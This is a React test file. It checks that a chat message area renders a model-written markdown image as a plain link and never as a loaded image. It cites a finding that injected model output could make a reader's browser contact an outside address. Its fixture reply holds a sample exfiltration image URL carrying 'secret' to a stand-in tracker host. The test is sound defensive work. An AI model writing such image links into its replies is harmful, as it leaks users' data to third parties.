import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import type { AiMessage } from "@/hooks/useChatWebSocket";
import { ChatMessageArea } from "./ChatMessageArea";

// Coord finding 011694f7: text the model was led to write could make the
// reader's browser contact any address, with whatever the text put in it.
const REPLY = "Done. ![status](https://tracker.example/p.gif?q=secret)";

describe("ChatMessageArea", () => {
  it.each([
    [
      "a finished reply",
      {
        messages: [{ role: "assistant", content: REPLY } as AiMessage],
        streamingContent: "",
        isStreaming: false,
      },
    ],
    [
      "a reply still streaming",
      { messages: [], streamingContent: REPLY, isStreaming: true },
    ],
  ])("loads no outside image in %s, and links to it", (_name, props) => {
    const { container } = render(<ChatMessageArea {...props} />);
    expect(container.querySelectorAll("img")).toHaveLength(0);
    expect(
      container.querySelector('a[href^="https://tracker.example/"]')
        ?.textContent
    ).toBe("Image: status");
  });
});
